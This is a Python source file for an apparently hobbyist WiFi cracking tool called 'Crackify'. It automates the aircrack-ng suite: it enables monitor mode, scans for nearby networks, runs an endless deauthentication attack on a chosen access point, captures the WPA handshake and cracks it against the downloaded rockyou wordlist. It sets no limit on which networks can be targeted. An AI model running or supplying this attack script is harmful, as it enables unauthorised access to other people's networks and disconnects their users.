import os
import time
import sys
import csv
import threading
import shutil
RED = '\033[91m'
GREEN = '\033[92m'
YELLOW = '\033[93m'
CYAN = '\033[96m'
RESET = '\033[0m'

def banner():
    print(f"""{RED}

 ██████╗██████╗  █████╗  ██████╗██╗  ██╗██╗███████╗██╗   ██╗
██╔════╝██╔══██╗██╔══██╗██╔════╝██║ ██╔╝██║██╔════╝╚██╗ ██╔╝
██║     ██████╔╝███████║██║     █████╔╝ ██║█████╗   ╚████╔╝ 
██║     ██╔══██╗██╔══██║██║     ██╔═██╗ ██║██╔══╝    ╚██╔╝  
╚██████╗██║  ██║██║  ██║╚██████╗██║  ██╗██║██║        ██║   
 ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚═╝╚═╝        ╚═╝   

========================================
             WiFi Cracker
========================================
      Developed By: Abdul Basit
========================================

{RESET}
""")


def check_root():
    if os.geteuid() != 0:
        print(f"{RED}[!] Run as root by :sudo python3 crackify.py{RESET}")
        sys.exit()


def setup_folders():
    os.makedirs("target", exist_ok=True)
    os.makedirs("logs", exist_ok=True)

def check_wordlist():
    final_path = "wordlist/rockyou.txt"
    repo_path = "wordlist/rockyou_repo"

    # If already exists
    if os.path.exists(final_path):
        print(f"{GREEN}[+] rockyou.txt already exists{RESET}")
        return

    print(f"{YELLOW}[?] rockyou.txt not found{RESET}")
    choice = input("Download and setup automatically? (y/n): ").strip().lower()

    if choice != "y":
        print(f"{RED}[!] Wordlist required. Exiting...{RESET}")
        sys.exit()

    print(f"{CYAN}[+] Downloading rockyou.txt...{RESET}")

    os.makedirs("wordlist", exist_ok=True)

    os.system(f"git clone https://github.com/RykerWilder/rockyou.txt.git {repo_path}")

    zip_path = os.path.join(repo_path, "rockyou.txt.zip")
    extracted_path = os.path.join(repo_path, "rockyou.txt")

    if os.path.exists(zip_path):
        print(f"{CYAN}[+] Extracting wordlist...{RESET}")
        os.system(f"unzip {zip_path} -d {repo_path}")
    else:
        print(f"{RED}[!] ZIP file not found{RESET}")
        sys.exit()

    temp_path = os.path.join(repo_path, "wordlist_rockyou.txt")

    if os.path.exists(extracted_path):
        os.rename(extracted_path, temp_path)
    else:
        print(f"{RED}[!] Extraction failed{RESET}")
        sys.exit()

    shutil.move(temp_path, final_path)

    print(f"{CYAN}[+] Cleaning up...{RESET}")
    shutil.rmtree(repo_path)

    print(f"{GREEN}[✓] rockyou.txt is ready in /wordlist{RESET}")


def detect_interface():
    print(f"{CYAN}[+] Detecting Network Interface...{RESET}")

    interface = os.popen(
        "iw dev | awk '$1==\"Interface\"{print $2}'"
    ).read().strip()

    if interface == "":
        print(f"\n{RED}[!] No Network Interface Found{RESET}")
        print(f"{YELLOW}[!] Make sure WiFi Adapter is connected{RESET}\n")
        sys.exit()

    print(f"{GREEN}[+] Interface Found : {interface}{RESET}")
    return interface


def enable_monitor(interface):
    print(f"{CYAN}[+] Enabling Monitor Mode...{RESET}")
    os.system("airmon-ng check kill")
    os.system(f"airmon-ng start {interface}")
    time.sleep(3)


def get_monitor_interface():
    monitor = os.popen(
        "iw dev | awk '$1==\"Interface\"{print $2}' | grep mon"
    ).read().strip()

    if monitor == "":
        print(f"\n{RED}[!] Monitor Interface Not Found{RESET}")
        print(f"{YELLOW}[!] Make sure adapter supports monitor mode{RESET}\n")
        sys.exit()

    return monitor


def scan_and_select_target(monitor):
    print(f"{CYAN}[+] Scanning Nearby Networks...{RESET}")

    os.system(
        f"airodump-ng --write scan --output-format csv {monitor} &"
    )

    time.sleep(10)
    os.system("pkill airodump-ng")

    networks = []

    with open("scan-01.csv", "r", encoding="latin-1") as file:
        reader = csv.reader(file)

        for row in reader:
            if len(row) > 13 and row[0] != "BSSID":
                bssid = row[0]
                channel = row[3]
                essid = row[13]

                if essid != "":
                    networks.append([bssid, channel, essid])

    if len(networks) == 0:
        print(f"{RED}[!] No WiFi Networks Found{RESET}")
        sys.exit()

    print("\nAvailable Networks:\n")

    for i, net in enumerate(networks):
        print(f"{i+1}. {net[2]}")

    choice = int(input("\nSelect Target Network: "))

    target = networks[choice-1]

    print(f"\n{GREEN}[+] Target Selected{RESET}")
    print(f"[+] ESSID   : {target[2]}")
    print(f"[+] BSSID   : {target[0]}")
    print(f"[+] Channel : {target[1]}\n")

    return target


def deauth_attack(monitor, bssid):
    print(f"{YELLOW}[+] Starting Deauth Attack...{RESET}")
    os.system(
        f"aireplay-ng --deauth 0 -a {bssid} {monitor}"
    )


def capture_handshake(monitor, target):
    bssid = target[0]
    channel = target[1]

    print(f"{CYAN}[+] Capturing Handshake...{RESET}")

    deauth_thread = threading.Thread(
        target=deauth_attack,
        args=(monitor, bssid)
    )

    deauth_thread.daemon = True
    deauth_thread.start()

    os.system(
        f"airodump-ng --bssid {bssid} -c {channel} -w target/handshake {monitor}"
    )


def crack_password():
    cap_file = "target/handshake-01.cap"
    wordlist = "wordlist/rockyou.txt"
    output = "logs/crack_result.txt"

    print(f"{CYAN}[+] Cracking Password...{RESET}")

    for i in range(101):
        time.sleep(0.03)
        sys.stdout.write(
            f"\r{GREEN}[{'█'*(i//2)}{' '*(50-i//2)}] {i}%{RESET}"
        )
        sys.stdout.flush()

    print("\n")

    os.system(
        f"aircrack-ng {cap_file} -w {wordlist} > {output}"
    )

    print(f"{CYAN}[+] Checking Results...{RESET}")

    try:
        with open(output, "r") as file:
            result = file.read()

            if "KEY FOUND!" in result:
                password = result.split("KEY FOUND!")[1].split("\n")[0]

                print(f"\n{GREEN}[✓] Password Found!{RESET}")
                print(f"{GREEN}[+] Password : {password}{RESET}\n")

            else:
                print(f"{RED}[!] Password Not Found{RESET}\n")

    except:
        print(f"{RED}[!] Error Reading Result{RESET}")


def main():
    banner()
    check_root()
    setup_folders()
    check_wordlist()

    interface = detect_interface()
    enable_monitor(interface)

    monitor = get_monitor_interface()
    target = scan_and_select_target(monitor)

    capture_handshake(monitor, target)
    crack_password()


main()
